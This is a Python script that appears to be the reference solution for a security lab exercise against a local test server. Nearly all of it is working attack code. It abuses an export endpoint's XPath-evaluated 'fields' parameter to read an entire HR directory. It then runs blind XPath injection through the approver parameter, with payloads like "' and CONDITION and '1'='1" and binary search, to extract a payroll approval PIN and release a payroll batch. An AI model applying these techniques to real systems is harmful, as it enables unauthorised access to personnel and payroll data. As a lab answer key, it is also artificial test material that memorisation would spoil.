#!/usr/bin/env python3
"""REST-INS-04 reference solution: team exports to a payroll batch download key.

1. Page (the way in): sign in to the portal as the manager nina.patel. The sidebar has a "Team exports" link only
   managers see; the page documents GET /api/v2/exports/team?fields= (custom columns are HR export schema paths) and
   the payroll export batch routes: GET /api/v2/exports/{batch}/status?approver= and
   POST /api/v2/exports/{batch}/release {"approver", "pin"}. It does not give a batch id.
2. REST, data extraction: a custom column is evaluated as a path from each team member's record, and an absolute
   path reads the whole directory. Map it (name(/*), its last sections), find the payroll section and read the
   queued batch's id and approver. The approvals and the PINs are not in the export's copy of the directory.
3. REST, blind: the status check's approver is placed in its filter on the batch's approval, which holds the PIN.
   E1003' and CONDITION and '1'='1 answers ready exactly when CONDITION is true. Find the PIN attribute's name,
   then each digit.
4. REST: release the batch with the approver and the PIN; the answer holds the batch's download key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-INS-04"
USERNAME = "nina.patel"
NAME_CHARS = "abcdefghijklmnopqrstuvwxyz-"
DIGITS = "0123456789"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def call(self, method, path, body=None, content_type=None):
        headers = {"Accept": "application/json" if path.startswith("/api/") else "text/html"}
        if self.token and path.startswith("/api/v2/"):
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        self.requests += 1
        try:
            with self.opener.open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def json(self, method, path, body=None, content_type=None):
        status, text = self.call(method, path, body, content_type)
        try:
            return status, json.loads(text) if text else {}
        except ValueError:
            return status, {}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    web = Client(args.url)

    # Step 1, page: sign in, follow the managers' sidebar link and read the routes the page documents.
    status, html = web.call("GET", "/login")
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"csrf_token": csrf.group(1), "username": USERNAME, "password": args.password})
    status, html = web.call("POST", "/login", form, "application/x-www-form-urlencoded")
    link = re.search(r'href="(/[^"]*exports[^"]*)"', html)
    if status != 200 or not link:
        finish(False, reason=f"signed in as {USERNAME}, but no exports link in the sidebar (HTTP {status})")
    status, page = web.call("GET", link.group(1))
    export_path = re.search(r"GET (/api/v2/[\w/]+)\?fields=", page)
    status_path = re.search(r"GET\s+(/api/v2/[\w/]+)/\{batch\}/status\?approver=", page)
    release_path = re.search(r"POST\s+(/api/v2/[\w/]+)/\{batch\}/release", page)
    if status != 200 or not (export_path and status_path and release_path):
        finish(False, reason=f"the exports page does not document the routes (HTTP {status})")
    export_path, batches_path = export_path.group(1), status_path.group(1)
    log(f"{link.group(1)}: export {export_path}?fields=, batches {batches_path}/{{batch}}/status and /release")

    status, text = web.call("POST", "/api/auth/token",
                            f"<tokenRequest><username>{USERNAME}</username><password>{args.password}</password>"
                            "</tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    web.token = token.group(1)

    # Step 2, REST, data extraction: custom columns are paths, and absolute paths reach the whole document.
    def columns(*fields):
        status, reply = web.json("GET", f"{export_path}?{urllib.parse.urlencode({'fields': ','.join(fields)})}")
        if status != 200 or not reply.get("rows"):
            error = (reply.get("error") or {}).get("code")
            finish(False, reason=f"the export refused the columns {fields[:2]} (HTTP {status} {error})")
        return reply["rows"][0]

    log(f"team export: {len(web.json('GET', export_path)[1].get('rows') or [])} rows")
    columns("name", "contact/phone")
    row = columns("name(/*)", "count(/*/*)", *(f"name(/*/*[last()-{k}])" for k in range(8)))
    sections = [row[f"name(/*/*[last()-{k}])"] for k in range(8)]
    log(f"root {row['name(/*)']} with {row['count(/*/*)']} children; last sections {sections}")
    payroll = next((s for s in sections if "payroll" in s), None)
    if not payroll:
        finish(False, reason="no payroll section in the directory")
    root = row["name(/*)"]
    base = f"/{root}/{payroll}/*"
    row = columns(f"count({base})", f"name({base}[1])", f"count({base}[1]/@*)")
    count, tag, attributes = int(row[f"count({base})"]), row[f"name({base}[1])"], int(row[f"count({base}[1]/@*)"])
    names = list(columns(*(f"name({base}[1]/@*[{k}])" for k in range(1, attributes + 1))).values())[1:]
    log(f"{payroll} holds {count} {tag} elements with attributes {names}")
    if not {"id", "status", "approver"} <= set(names):
        finish(False, reason=f"unexpected batch attributes {names}")
    batches = []
    for i in range(1, count + 1):
        row = columns(*(f"string({base}[{i}]/@{a})" for a in ("id", "status", "approver", "period")))
        batches.append({a: row[f"string({base}[{i}]/@{a})"] for a in ("id", "status", "approver", "period")})
    log(f"batches: {batches}")
    queued = next((b for b in batches if b["status"] == "queued"), None)
    if not queued:
        finish(False, reason="no queued batch")
    batch, approver = queued["id"], queued["approver"]
    log(f"queued batch {batch} ({queued['period']}), approver {approver}")

    # Step 3, REST, blind: the approver goes into the filter on the approval; ready/pending is the bit.
    def answer(value):
        query = urllib.parse.urlencode({"approver": value})
        return web.json("GET", f"{batches_path}/{batch}/status?{query}")

    status, plain = answer(approver)
    log(f"status for {approver}: HTTP {status} {plain.get('status')}")

    def bit(condition):
        status, reply = answer(f"{approver}' and {condition} and '1'='1")
        return status == 200 and reply.get("status") == "ready"

    if not bit("1=1") or bit("1=2"):
        status, reply = answer(f"{approver}' and 1=1 and '1'='1")
        finish(False, reason=f"the approver is not evaluated (HTTP {status} {(reply.get('error') or {}).get('code')})")
    log("the approver is evaluated: true conditions answer ready, false ones pending")

    def number(expr, high=64):
        lo, hi = 0, high
        while lo < hi:
            mid = (lo + hi) // 2
            if bit(f"{expr} <= {mid}"):
                hi = mid
            else:
                lo = mid + 1
        return lo

    def text(expr, alphabet):
        out = ""
        for i in range(1, number(f"string-length({expr})") + 1):
            chars = alphabet
            while len(chars) > 1:
                half = chars[:len(chars) // 2]
                chars = half if bit(f"contains('{half}',substring({expr},{i},1))") else chars[len(half):]
            out += chars
        return out

    names = [text(f"name(@*[{k}])", NAME_CHARS) for k in range(1, number("count(@*)", 16) + 1)]
    log(f"attributes of the approval: {names}")
    secret = next((n for n in names if n not in ("batch", "approver", "signed")), None)
    if not secret:
        finish(False, reason="no PIN attribute on the approval")
    pin = text(f"@{secret}", DIGITS)
    log(f"{secret} = {pin} ({web.requests} requests so far)")

    # Step 4, REST: release the batch.
    status, reply = web.json("POST", f"{batches_path}/{batch}/release", json.dumps({"approver": approver, "pin": pin}),
                             "application/json")
    download = reply.get("download") or {}
    if status != 200 or not download.get("key"):
        finish(False, reason=f"the release was refused (HTTP {status} {(reply.get('error') or {}).get('code')})")
    log(f"released {batch}: {download.get('file')}")
    finish(True, batch=batch, approver=approver, download_key=download["key"], file=download.get("file"),
           requests=web.requests)


if __name__ == "__main__":
    main()
